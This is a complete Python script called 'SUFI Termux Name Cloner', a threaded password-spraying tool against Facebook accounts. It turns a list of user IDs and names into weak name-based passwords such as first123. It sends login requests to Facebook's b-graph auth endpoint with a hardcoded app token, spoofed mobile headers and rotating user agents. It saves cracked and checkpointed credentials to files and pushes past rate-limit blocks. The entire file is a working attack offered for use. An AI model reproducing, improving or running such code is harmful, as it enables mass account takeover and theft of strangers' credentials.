#!/usr/bin/env python3
"""
SUFI Termux Name Cloner - requests edition (threaded keep-alive, mobile 4G tuned).

- Uses the requests library (requests.Session keep-alive per thread).
- Streams FULL name list from top (no 50k cap).
- Same name-based password templates + b-graph /auth/login request as ROOH.
- Fixed single-line HUD: Checked / Speed / OK / CP / Blk (no Left line, no per-account line).
- Random iPhone UA per request, 405 treated like ROOH name mode, 368/613 = Blk (no pause).
- Hits -> simpleok.txt / simplecp.txt.
- On Ctrl+C / end: used names move to used_names.txt and are removed from names_full.txt.gz.

Termux install:
  pkg install -y python git
  pip install requests
Run:
  python sufi_runner.py
"""

import gzip
import json
import os
import random
import re
import shutil
import signal
import sys
import threading
import time
import urllib.parse
import uuid
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

try:
    import requests
    from requests.adapters import HTTPAdapter
except ImportError:
    print("[!] Missing 'requests'. Run: pip install requests")
    sys.exit(1)

BASE_DIR = Path(__file__).resolve().parent
FULL_FILE = BASE_DIR / "names_full.txt.gz"
USED_FILE = BASE_DIR / "used_names.txt"
PENDING_FILE = BASE_DIR / "pending_remove.txt"
STATE_FILE = BASE_DIR / "state.json"
OK_FILE = BASE_DIR / "simpleok.txt"
CP_FILE = BASE_DIR / "simplecp.txt"
USED_HEADER = "# Used names - appended by sufi_runner.py\n"

ENDPOINT = os.environ.get("SUFI_ENDPOINT", "https://b-graph.facebook.com/auth/login")
try:
    WORKERS = max(1, min(150, int(os.environ.get("SUFI_WORKERS", "50"))))
except Exception:
    WORKERS = 50
REQUEST_TIMEOUT = 8.0

RANDOM_IPHONE_UAS = [
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_7_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.7.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.7 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_11 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.7.11 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_10 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.7.10 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.7 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/132.0.6834.122 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/131.0.6778.154 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/130.0.6723.107 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/129.0.6668.69 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/127.0.6533.107 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/132.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/131.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/131.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) EdgiOS/127.0.2651.109 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) EdgiOS/130.0.2849.80 Mobile/15E148 Safari/605.1.15",
]

BGRAPH_HEADERS = {
    "Host": "graph.facebook.com",
    "User-Agent": RANDOM_IPHONE_UAS[0],
    "Content-Type": "application/x-www-form-urlencoded",
    "X-FB-Net-HNI": "25227",
    "X-FB-SIM-HNI": "29752",
    "X-FB-Connection-Type": "MOBILE.LTE",
    "X-Tigon-Is-Retry": "False",
    "x-fb-session-id": "nid=jiZ+yNNBgbwC;pid=Main;tid=132;",
    "x-fb-device-group": "5120",
    "X-FB-Friendly-Name": "ViewerReactionsMutation",
    "X-FB-Request-Analytics-Tags": "graphservice",
    "X-FB-HTTP-Engine": "Liger",
    "X-FB-Client-IP": "True",
    "X-FB-Server-Cluster": "True",
    "x-fb-connection-token": "d29d67d37eca387482a8a5b740f84f62",
    "Accept-Encoding": "identity",
    "Connection": "keep-alive",
}

STOP = threading.Event()
USED_LOCK = threading.Lock()
USED_ROWS = []
USED_UIDS = set()
STATS_LOCK = threading.Lock()
STATS = {
    "checked": 0, "ok": 0, "cp": 0, "err": 0, "blk": 0,
    "speed": 0.0, "peak": 0.0, "t0": 0.0, "last_t": 0.0, "last_checked": 0,
}
COUNT_LOCK = threading.Lock()
OUTSTANDING = 0
FILE_LOCK = threading.Lock()
HUD_LOCK = threading.Lock()
HUD_LAST_LEN = 0
THREAD_LOCAL = threading.local()


# ---------------------------------------------------------------------------
# Name list / state helpers
# ---------------------------------------------------------------------------
def parse_row(line):
    s = line.strip().lstrip("\ufeff")
    if not s or s.startswith("#") or "|" not in s:
        return None
    parts = [p.strip() for p in s.split("|")]
    uid = parts[0] if parts else ""
    if not uid.isdigit():
        return None
    first = parts[1] if len(parts) >= 2 else ""
    last = parts[2] if len(parts) >= 3 else ""
    if first and not last and " " in first:
        sp = first.split()
        first, last = sp[0], sp[-1]
    if not first and last:
        first, last = last, ""
    if not first:
        return None
    return (uid, first, last)


def row_line(row):
    return f"{row[0]}|{row[1]}|{row[2]}\n"


def read_rows(path):
    rows = []
    seen = set()
    if not path.exists():
        return rows
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            row = parse_row(raw)
            if not row or row[0] in seen:
                continue
            seen.add(row[0])
            rows.append(row)
    return rows


def count_rows(path):
    if not path.exists():
        return 0
    n = 0
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            s = raw.strip().lstrip("\ufeff")
            if s and not s.startswith("#"):
                n += 1
    return n


def ensure_used_file():
    if not USED_FILE.exists() or USED_FILE.stat().st_size == 0:
        with open(USED_FILE, "w", encoding="utf-8", newline="\n") as f:
            f.write(USED_HEADER)


def clear_pending():
    with open(PENDING_FILE, "w", encoding="utf-8", newline="\n") as f:
        pass


def ensure_files():
    ensure_used_file()
    if not PENDING_FILE.exists():
        clear_pending()
    for p in (OK_FILE, CP_FILE):
        if not p.exists():
            p.touch()


def save_state(remaining, used):
    tmp = STATE_FILE.with_name(STATE_FILE.name + ".tmp")
    with open(tmp, "w", encoding="utf-8", newline="\n") as f:
        json.dump({"remaining": int(remaining), "used": int(used)}, f)
    os.replace(tmp, STATE_FILE)


def count_full():
    n = 0
    with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            if raw.strip():
                n += 1
    return n


def rewrite_full_excluding(exclude_uids):
    tmp = FULL_FILE.with_name(FULL_FILE.name + ".tmp")
    kept = 0
    with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as fi, \
            gzip.open(tmp, "wt", encoding="utf-8", errors="ignore", newline="\n", compresslevel=6) as fo:
        for raw in fi:
            s = raw.strip()
            if not s or s.startswith("#"):
                continue
            uid = s.split("|", 1)[0].strip()
            if uid in exclude_uids:
                continue
            fo.write(s + "\n")
            kept += 1
    os.replace(tmp, FULL_FILE)
    return kept


def rewrite_full_with_restore(used_rows):
    tmp = FULL_FILE.with_name(FULL_FILE.name + ".tmp")
    seen = set()
    total = 0
    with gzip.open(tmp, "wt", encoding="utf-8", errors="ignore", newline="\n", compresslevel=6) as fo:
        for row in used_rows:
            uid = row[0]
            if uid in seen:
                continue
            seen.add(uid)
            fo.write(row_line(row))
            total += 1
        with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as fi:
            for raw in fi:
                s = raw.strip()
                if not s or s.startswith("#"):
                    continue
                uid = s.split("|", 1)[0].strip()
                if uid in seen:
                    continue
                seen.add(uid)
                fo.write(s + "\n")
                total += 1
    os.replace(tmp, FULL_FILE)
    return total


def load_state():
    ensure_files()
    pending = read_rows(PENDING_FILE)
    if pending:
        print("[i] Recovering last run's pending removals...", flush=True)
        pending_uids = {r[0] for r in pending}
        used_rows = read_rows(USED_FILE)
        have = {r[0] for r in used_rows}
        missing = [r for r in pending if r[0] not in have]
        if missing:
            with open(USED_FILE, "a", encoding="utf-8", newline="\n") as f:
                for r in missing:
                    f.write(row_line(r))
        remaining = rewrite_full_excluding(pending_uids)
        clear_pending()
        used_count = len(have) + len(missing)
        save_state(remaining, used_count)
        return remaining, used_count

    if STATE_FILE.exists():
        try:
            with open(STATE_FILE, "r", encoding="utf-8") as f:
                st = json.load(f)
            rem = int(st["remaining"])
            used = int(st["used"])
            if rem >= 0 and used >= 0:
                actual_used = count_rows(USED_FILE)
                if actual_used != used:
                    save_state(rem, actual_used)
                return rem, actual_used
        except Exception:
            pass

    remaining = count_full()
    used_count = count_rows(USED_FILE)
    save_state(remaining, used_count)
    return remaining, used_count


# ---------------------------------------------------------------------------
# Password templates (same as ROOH Option 2)
# ---------------------------------------------------------------------------
def _apply_name_case(raw_name, mode_token):
    if not raw_name:
        return ""
    if mode_token.isupper():
        return raw_name.upper()
    if mode_token[0].isupper():
        return raw_name[:1].upper() + raw_name[1:].lower()
    return raw_name.lower()


def build_passwords_from_templates(first_name, last_name, templates):
    fn = str(first_name or "").strip()
    ln = str(last_name or "").strip()
    out = []
    seen = set()
    for tpl in templates:
        t = str(tpl or "").strip()
        if not t:
            continue
        has_first = bool(re.search(r"first", t, re.I))
        has_last = bool(re.search(r"last", t, re.I))
        if has_first and not fn:
            continue
        if has_last and not ln:
            continue
        pw = re.sub(
            r"(?i)(first|last)",
            lambda m: _apply_name_case(fn if m.group(1).lower() == "first" else ln, m.group(1)),
            t,
        )
        if pw and pw not in seen:
            seen.add(pw)
            out.append(pw)
    return tuple(out)


def prompt_name_password_templates():
    print("\n=== SELECT NAME-BASED PASSWORD TEMPLATE (CASE-SENSITIVE) ===")
    print("  [1 / A] Lowercase Default : first123, last123, first12345, last12345")
    print("  [2 / B] Capitalized Mode  : First123, Last123, First12345, Last12345")
    print("  [3 / C] Manual Custom     : Enter your own patterns (e.g. first786 First321 last1122)")
    ch = input("SELECT OPTION (1/2/3 or A/B/C) [Default: 1]: ").strip().upper()
    if ch in ("2", "B"):
        return "B", ("First123", "Last123", "First12345", "Last12345")
    if ch in ("3", "C"):
        print("\n=== MANUAL CASE-SENSITIVE TEMPLATE MODE ===")
        print("Rules: 'first' = lowercase | 'First' = Capitalized | 'FIRST' = ALL CAPS")
        print("Examples: first786 first321 Last123  (separate with spaces or commas)")
        while True:
            raw = input("Enter templates: ").strip()
            parts = [p.strip() for p in re.split(r"[, \t]+", raw) if p.strip()]
            if parts:
                return "C", tuple(parts)
            print("[!] Please enter at least 1 password pattern.")
    return "A", ("first123", "last123", "first12345", "last12345")


def first_list_row():
    with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            row = parse_row(raw)
            if row:
                return row
    return None


def creationyear(uid):
    if len(uid) == 15:
        if uid.startswith(("1000000000", "100000000", "10000000", "1000000",
                           "1000001", "1000002", "1000003", "1000004", "1000005")):
            return "2009"
        if uid.startswith(("1000006", "1000007", "1000008", "1000009", "100001")):
            return "2010"
        if uid.startswith(("100002", "100003")):
            return "2011"
        if uid.startswith("100004"):
            return "2012"
        if uid.startswith(("100005", "100006")):
            return "2013"
        if uid.startswith(("100007", "100008")):
            return "2014"
        if uid.startswith("100009"):
            return "2015"
        if uid.startswith("10001"):
            return "2016"
        if uid.startswith("10002"):
            return "2017"
        if uid.startswith("10003"):
            return "2018"
        if uid.startswith("10004"):
            return "2019"
        if uid.startswith("10005"):
            return "2020"
        if uid.startswith("10006"):
            return "2021"
        if uid.startswith(("10007", "10008")):
            return "2022"
        if uid.startswith("10009"):
            return "2023"
        return "2024+"
    if len(uid) in (9, 10):
        return "2008"
    if len(uid) == 8:
        return "2007"
    if len(uid) == 7:
        return "2006"
    if len(uid) == 14 and uid.startswith("61"):
        return "2024"
    return "Unknown"


# ---------------------------------------------------------------------------
# HUD (one fixed line, no Left, no scrolling)
# ---------------------------------------------------------------------------
def _hud_line_text():
    now = time.time()
    with STATS_LOCK:
        dt = now - STATS["last_t"]
        if dt >= 0.2:
            inst = (STATS["checked"] - STATS["last_checked"]) / dt
            STATS["speed"] = inst
            STATS["last_checked"] = STATS["checked"]
            STATS["last_t"] = now
            if inst > STATS["peak"]:
                STATS["peak"] = inst
        checked = STATS["checked"]
        ok, cp, blk = STATS["ok"], STATS["cp"], STATS["blk"]
        speed = STATS["speed"]
    cols = shutil.get_terminal_size((60, 20)).columns
    candidates = [
        f"Checked:{checked:,} | {speed:.1f}/s | OK:{ok:,} | CP:{cp:,} | Blk:{blk:,}",
        f"Checked:{checked:,} {speed:.1f}/s OK:{ok:,} CP:{cp:,} Blk:{blk:,}",
        f"Checked:{checked:,} {speed:.0f}/s OK:{ok:,} CP:{cp:,} Blk:{blk:,}",
        f"Chk:{checked:,} {speed:.0f}/s O:{ok:,} P:{cp:,} B:{blk:,}",
    ]
    for c in candidates:
        if len(c) <= cols - 1:
            return c
    return candidates[-1]


def render_hud(state_remaining=None):
    global HUD_LAST_LEN
    msg = _hud_line_text()
    with HUD_LOCK:
        pad = max(0, HUD_LAST_LEN - len(msg))
        sys.stdout.write("\r" + msg + (" " * pad))
        sys.stdout.flush()
        HUD_LAST_LEN = len(msg)


def hud_line(text):
    global HUD_LAST_LEN
    visible = len(re.sub(r"\x1b\[[0-9;]*m", "", text))
    with HUD_LOCK:
        pad = max(0, HUD_LAST_LEN - visible)
        sys.stdout.write("\r" + text + (" " * pad) + "\n")
        sys.stdout.flush()
        HUD_LAST_LEN = 0


# ---------------------------------------------------------------------------
# requests session + request
# ---------------------------------------------------------------------------
def get_session():
    s = getattr(THREAD_LOCAL, "session", None)
    if s is None:
        s = requests.Session()
        s.trust_env = False
        adapter = HTTPAdapter(pool_connections=4, pool_maxsize=4)
        s.mount("https://", adapter)
        s.mount("http://", adapter)
        THREAD_LOCAL.session = s
    s.cookies.clear()
    return s


def save_simple(path, uid, pw):
    with FILE_LOCK:
        with open(path, "a", encoding="utf-8", newline="\n") as f:
            f.write(f"{uid}|{pw}\n")
            f.flush()


def make_body(uid, pw):
    return urllib.parse.urlencode({
        "adid": str(uuid.uuid4()), "format": "json",
        "device_id": str(uuid.uuid4()), "cpl": "true",
        "family_device_id": str(uuid.uuid4()),
        "credentials_type": "device_based_login_password",
        "error_detail_type": "button_with_disabled",
        "source": "device_based_login", "email": str(uid),
        "password": str(pw),
        "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
        "generate_session_cookies": "1", "meta_inf_fbmeta": "",
        "advertiser_id": str(uuid.uuid4()),
        "currently_logged_in_userid": "0", "locale": "en_US",
        "client_country_code": "US", "method": "auth.login",
        "fb_api_req_friendly_name": "authenticate",
        "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler",
        "api_key": "882a8490361da98702bf97a021ddc14d",
    })


def _is_email_confirm_error(err_obj):
    try:
        if not isinstance(err_obj, dict):
            return False
        msg = str(err_obj.get("message", "") or "").lower()
        sub = err_obj.get("error_subcode")
        if str(sub) == "1348058":
            return True
        if "confirm" in msg and ("e-mail" in msg or "email" in msg):
            return True
    except Exception:
        pass
    return False


def _is_cp_error(err_obj):
    try:
        if not isinstance(err_obj, dict):
            return False
        msg = str(err_obj.get("message", "") or "").lower()
        if "www.facebook.com" not in msg:
            return False
        if _is_email_confirm_error(err_obj):
            return False
        return True
    except Exception:
        return False


def process_uid(row, templates):
    """Returns (completed, counted_as_checked)."""
    uid, first, last = row
    passwords = build_passwords_from_templates(first, last, templates)
    if not passwords:
        return True, False

    real_reply = False
    session = get_session()
    for pw in passwords:
        if STOP.is_set():
            return False, real_reply

        res = None
        net_counted = False
        while not STOP.is_set():
            try:
                headers = dict(BGRAPH_HEADERS)
                headers["User-Agent"] = random.choice(RANDOM_IPHONE_UAS)
                resp = session.post(
                    ENDPOINT, data=make_body(uid, pw), headers=headers,
                    allow_redirects=False, timeout=REQUEST_TIMEOUT
                )
                try:
                    res = resp.json()
                except Exception:
                    with STATS_LOCK:
                        STATS["err"] += 1
                    res = None
                break
            except Exception:
                session.cookies.clear()
                if not net_counted:
                    with STATS_LOCK:
                        STATS["err"] += 1
                    net_counted = True
                if STOP.is_set():
                    return False, real_reply
                time.sleep(0.4)

        if STOP.is_set():
            return False, real_reply
        if res is None:
            return True, real_reply

        real_reply = True
        if isinstance(res, dict) and "session_key" in res:
            save_simple(OK_FILE, uid, pw)
            with STATS_LOCK:
                STATS["ok"] += 1
            hud_line(f"\033[1;32m[OK]\033[0m (SUFI-NAME) = {uid} = {pw} = {creationyear(uid)}")
            return True, True

        err_obj = res.get("error", {}) if isinstance(res, dict) else {}
        if _is_email_confirm_error(err_obj):
            save_simple(OK_FILE, uid, pw)
            with STATS_LOCK:
                STATS["ok"] += 1
            hud_line(f"\033[1;32m[OK]\033[0m (SUFI-NAME) = {uid} = {pw} = {creationyear(uid)}")
            return True, True
        if _is_cp_error(err_obj):
            save_simple(CP_FILE, uid, pw)
            with STATS_LOCK:
                STATS["cp"] += 1
            hud_line(f"\033[1;31m[CP]\033[0m (SUFI-NAME CP) = {uid} = {pw} = {creationyear(uid)}")
            return True, True

        err_msg = str(err_obj.get("message", "") or "")
        err_low = err_msg.lower()
        err_code = err_obj.get("code")

        if err_code in (368, 613) or any(
            tok in err_low for tok in
            ("temporarily blocked", "too many", "calls to this api", "please try again later")
        ):
            with STATS_LOCK:
                STATS["blk"] += 1
            return True, False

        # 405 / abusive / disallowed / 401 / wrong password:
        # same as ROOH name mode -> real reply, try next password template.
        if err_code == 400 or "invalid username or email" in err_low \
                or "doesn't appear to belong" in err_low \
                or "does not appear to belong" in err_low:
            return True, True

    return True, real_reply


def worker(row, templates, sem):
    global OUTSTANDING
    try:
        if STOP.is_set():
            return
        completed, counted = process_uid(row, templates)
        if completed:
            with USED_LOCK:
                if row[0] not in USED_UIDS:
                    USED_UIDS.add(row[0])
                    USED_ROWS.append(row)
            if counted:
                with STATS_LOCK:
                    STATS["checked"] += 1
    finally:
        with COUNT_LOCK:
            OUTSTANDING -= 1
        sem.release()


def finalize_session(state):
    with USED_LOCK:
        rows = list(USED_ROWS)
    if not rows:
        return
    uids = {r[0] for r in rows}
    ensure_used_file()
    with open(PENDING_FILE, "a", encoding="utf-8", newline="\n") as pf, \
            open(USED_FILE, "a", encoding="utf-8", newline="\n") as uf:
        for r in rows:
            line = row_line(r)
            pf.write(line)
            uf.write(line)
        pf.flush()
        uf.flush()
    remaining = rewrite_full_excluding(uids)
    clear_pending()
    state["remaining"] = remaining
    state["used"] = state["used"] + len(rows)
    save_state(remaining, state["used"])


def run_tool(state):
    global OUTSTANDING, HUD_LAST_LEN, STATS
    mode_code, templates = prompt_name_password_templates()

    sample = first_list_row()
    if sample:
        sample_pws = build_passwords_from_templates(sample[1], sample[2], templates)
        print(f"\n[+] Templates ({mode_code}) : {list(templates)}")
        print(f"[+] Sample {sample[0]} ({sample[1]} {sample[2]}) -> Passwords: {list(sample_pws)}")

    print(f"[+] Names left: {state['remaining']:,} | Workers: {WORKERS} (requests mode)")
    print(f"[+] OK -> {OK_FILE.name} | CP -> {CP_FILE.name}")
    print("[+] Auto-starting... Ctrl+C stops & saves the session.\n")

    ensure_files()
    for p in (OK_FILE, CP_FILE):
        try:
            p.touch(exist_ok=True)
        except Exception:
            pass

    STOP.clear()
    with USED_LOCK:
        USED_ROWS.clear()
        USED_UIDS.clear()
    t0 = time.time()
    with STATS_LOCK:
        STATS = {
            "checked": 0, "ok": 0, "cp": 0, "err": 0, "blk": 0,
            "speed": 0.0, "peak": 0.0, "t0": t0, "last_t": t0, "last_checked": 0,
        }
    with COUNT_LOCK:
        OUTSTANDING = 0
    HUD_LAST_LEN = 0

    sem = threading.Semaphore(max(2, WORKERS * 2))
    pool = ThreadPoolExecutor(max_workers=WORKERS)
    old_sigint = signal.getsignal(signal.SIGINT)
    sys.stdout.write("\033[?25l")
    sys.stdout.flush()

    try:
        last_hud = 0.0
        with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as f:
            for raw in f:
                if STOP.is_set():
                    break
                row = parse_row(raw)
                if not row:
                    continue
                acquired = False
                while not STOP.is_set():
                    if sem.acquire(timeout=0.2):
                        acquired = True
                        break
                    render_hud(state["remaining"])
                if STOP.is_set():
                    if acquired:
                        sem.release()
                    break
                with COUNT_LOCK:
                    OUTSTANDING += 1
                pool.submit(worker, row, templates, sem)
                now = time.time()
                if now - last_hud >= 0.2:
                    render_hud(state["remaining"])
                    last_hud = now
    except KeyboardInterrupt:
        STOP.set()
        hud_line("\n[!] Ctrl+C - stopping, waiting for current requests...")
    finally:
        pool.shutdown(wait=False)
        while True:
            with COUNT_LOCK:
                out = OUTSTANDING
            if out <= 0:
                break
            render_hud(state["remaining"])
            try:
                time.sleep(0.15)
            except KeyboardInterrupt:
                pass
        pool.shutdown(wait=True)
        try:
            signal.signal(signal.SIGINT, signal.SIG_IGN)
        except Exception:
            pass
        try:
            sys.stdout.write("\033[?25h")
            sys.stdout.flush()
            with USED_LOCK:
                used_now = len(USED_ROWS)
            with STATS_LOCK:
                st = dict(STATS)
            elapsed = max(0.001, time.time() - st["t0"])
            avg_speed = st["checked"] / elapsed
            peak_speed = max(st["peak"], avg_speed)
            print()
            if used_now:
                finalize_session(state)
            print(f"\n[?] NAME-LIST Stopped | Checked: {st['checked']:,} | OK: {st['ok']} "
                  f"| CP: {st['cp']} | Err:{st['err']:,} Blk:{st['blk']:,} "
                  f"| Avg: {avg_speed:.1f}/s | Peak: {peak_speed:.1f}/s")
            print(f"    OK saved -> {OK_FILE.name} | CP saved -> {CP_FILE.name}")
            print(f"    Session used -> {USED_FILE.name}: {used_now:,} | Names left: {state['remaining']:,}")
        finally:
            try:
                signal.signal(signal.SIGINT, old_sigint)
            except Exception:
                pass

    input("\nPress Enter to return to menu...")


# ---------------------------------------------------------------------------
# Menu
# ---------------------------------------------------------------------------
def reset_all(state):
    if state["used"] <= 0 and not read_rows(USED_FILE):
        print("\n[!] used_names.txt is already empty.")
        input("Press Enter...")
        return
    ans = input(f"\nMove {state['used']:,} used names back to the full list? [y/N]: ").strip().lower()
    if ans not in ("y", "yes"):
        return
    print("[i] Rebuilding full list...", flush=True)
    used_rows = read_rows(USED_FILE)
    remaining = rewrite_full_with_restore(used_rows)
    with open(USED_FILE, "w", encoding="utf-8", newline="\n") as f:
        f.write(USED_HEADER)
    clear_pending()
    state["remaining"] = remaining
    state["used"] = 0
    save_state(remaining, 0)
    print(f"[+] Restored. Remaining: {remaining:,} | Used: 0")
    input("Press Enter...")


def print_menu(state):
    line = "=" * 58
    print("\033[2J\033[H", end="")
    print(line)
    print("             SUFI TERMUX NAME CLONER")
    print(line)
    print(f"  Names left to run : {state['remaining']:,}")
    print(f"  Used names        : {state['used']:,}")
    print(f"  Full list         : {FULL_FILE.name} ({FULL_FILE.stat().st_size / 1048576:.1f} MB)")
    print("-" * 58)
    print("  [1] Run tool")
    print("  [2] Reset (move used names back to full list)")
    print("  [0] Exit")
    print(line)


def main():
    if not FULL_FILE.exists():
        print(f"[!] Missing {FULL_FILE.name}. Put it next to this script.")
        return 1

    print("[i] Loading name list state...", flush=True)
    rem, used = load_state()
    state = {"remaining": rem, "used": used}

    while True:
        print_menu(state)
        try:
            choice = input("Choose [1/2/0] [Default: 1]: ").strip().lower()
        except EOFError:
            print("\nBye.")
            break
        if not choice:
            choice = "1"
        if choice in ("0", "q", "exit"):
            print("Bye.")
            break
        elif choice in ("1", "run"):
            run_tool(state)
        elif choice in ("2", "reset"):
            reset_all(state)
        else:
            print("[!] Choose 1, 2 or 0.")
            input("Press Enter...")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\nBye.")
        sys.exit(0)
